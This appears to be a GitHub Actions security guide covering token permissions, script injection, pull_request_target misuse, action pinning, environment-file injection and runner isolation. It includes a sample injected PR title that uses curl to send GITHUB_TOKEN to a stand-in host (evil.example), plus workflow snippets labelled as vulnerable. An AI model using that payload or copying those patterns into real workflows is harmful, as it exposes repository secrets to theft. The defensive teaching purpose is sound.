---
title: Actions Security Notes
---

# Actions Security Notes

A GitHub Actions runner is an execution environment with access to repository source, `GITHUB_TOKEN`, deployment secrets, and cloud OIDC federation. Every workflow change should be evaluated against a single question: **can an untrusted actor influence what code runs, which tokens are issued, or what artifacts are produced?**

## Least-Privilege `GITHUB_TOKEN` Permissions

By default, new organizations or older repositories may grant `GITHUB_TOKEN` broad read-write permissions across contents, packages, and pull requests. Lock down the token at the top of every workflow with `permissions: {}` (zero access) or `permissions: contents: read`, then grant write scopes only to the specific job that needs them:

```yaml
permissions: {}

jobs:
  lint:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          persist-credentials: false
      - run: npm ci && npm run lint

  comment-pr:
    needs: lint
    runs-on: ubuntu-latest
    permissions:
      pull-requests: write
    steps:
      - run: echo "Posting summary..."
```

Setting `persist-credentials: false` on `actions/checkout` prevents the runner from leaving the `GITHUB_TOKEN` embedded in `.git/config` on disk, where a compromised build script or test dependency could read it and push commits or tags.

## Preventing Script Injection (`${{ ... }}` in `run:`)

GitHub Actions evaluates `${{ ... }}` expressions **before** passing the `run:` script to the shell. If an expression contains attacker-controlled data—such as a pull request title, branch name (`github.head_ref`), commit message, or issue body—the attacker can break out of quotes and execute arbitrary commands.

**Vulnerable:**

```yaml
- name: Greet PR author (VULNERABLE)
  run: echo "Checking PR: ${{ github.event.pull_request.title }}"
```

A PR titled `foo"; curl -s https://evil.example/exfil?t=$GITHUB_TOKEN #` executes `curl` directly on the runner.

**Safe:**

```yaml
- name: Check PR title safely
  env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: |
    printf 'Checking PR: %s\n' "$PR_TITLE"
```

When passed through `env:`, the shell treats `"$PR_TITLE"` as data rather than syntax. Never use `eval`, unquoted `$VAR`, or `sh -c "$VAR"` on environment variables populated from `github.event.*`.

## The `pull_request_target` Trap

Workflows triggered by `pull_request` from a fork run in the fork's context with a read-only `GITHUB_TOKEN` and no secrets. To allow workflows to label or comment on fork PRs, GitHub provides `pull_request_target`, which runs in the **base repository's context** with a read-write `GITHUB_TOKEN` and access to repository secrets.

Combining `pull_request_target` with checking out and executing the PR's head commit is a critical remote code execution vulnerability:

```yaml
# DANGEROUS: never check out PR head and run build/test scripts under pull_request_target
on:
  pull_request_target:

jobs:
  unsafe:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: npm test # Executes attacker's package.json scripts with base repo secrets!
```

### Safe Patterns for Fork PRs

- **Prefer `pull_request`** for all build, lint, and test jobs. Use a separate `workflow_run` workflow (triggered after the `pull_request` workflow completes) if you need privileged tokens to post comments or upload results from an untrusted artifact—and treat downloaded artifacts as untrusted data (never execute binaries or `source` files from them).
- **If you must use `pull_request_target`**, never check out `github.event.pull_request.head.sha` and never run package managers, compilers, or scripts from the PR. Only inspect metadata via the GitHub API.

## Pinning Third-Party Actions to Immutable SHAs

Git tags (`@v4`, `@v4.2.0`) are mutable pointers. If an action maintainer's account is compromised—or a transitive action dependency is hijacked—an attacker can force-push a tag to point to malicious code, silently compromising every workflow referencing `@v4`.

Always pin external actions to their full 40-character commit SHA and keep the human-readable tag as a trailing comment for Dependabot or Renovate to update:

```yaml
- uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
```

For organizations requiring defense-in-depth, enable repository/organization policy **Allow select actions and reusable workflows** and pair SHA pinning with workflow dependency lockfiles (covered in [Workflow Dependency Lockfiles with gh actions-lock](04b-workflow-dependency-lockfiles.md)).

## Environment File Injection (`$GITHUB_ENV` and `$GITHUB_PATH`)

Build scripts running in a step can write to `$GITHUB_ENV` and `$GITHUB_PATH` to mutate later steps. If a step processes untrusted input and writes it to `$GITHUB_ENV`, an attacker can inject `NODE_OPTIONS` or `LD_PRELOAD` into subsequent steps:

```bash
# Safe delimiter syntax prevents multiline value injection into GITHUB_ENV
{
  echo "PARSED_VALUE<<EOF_MARKER_${RANDOM}"
  printf '%s\n' "$UNTRUSTED_INPUT"
  echo "EOF_MARKER_${RANDOM}"
} >> "$GITHUB_ENV"
```

## Self-Hosted Runner Isolation

GitHub-hosted runners are ephemeral VMs destroyed after every job. Self-hosted runners that persist state across jobs introduce severe lateral-movement risks:

- **Never attach persistent self-hosted runners to public repositories.** Any fork PR can trigger a workflow (or wait for a maintainer-approved run) and leave a persistent backdoor on the runner host.
- **Use ephemeral, just-in-time (JIT) runners** (such as Actions Runner Controller on Kubernetes) where each job gets a fresh Pod/VM that is destroyed on exit.
- **Restrict outbound network egress** from sensitive build/release runners using network policies or an egress-auditing step so compromised dependencies cannot exfiltrate tokens or source code.

## Security Audit Checklist

| Control | Verification |
| :--- | :--- |
| Top-level `permissions:` | Set to `{}` or `contents: read`; write scopes only on specific jobs |
| `actions/checkout` credentials | `persist-credentials: false` unless the job explicitly pushes commits/tags |
| Untrusted context variables | Zero `${{ github.event.* }}` or `${{ github.head_ref }}` inside `run:` blocks |
| `pull_request_target` usage | Never checks out `head.sha` or executes PR code |
| Third-party `uses:` references | 100% pinned to 40-character commit SHAs |
| Cloud authentication | OIDC (`id-token: write`) with branch/environment `sub` claim restrictions |
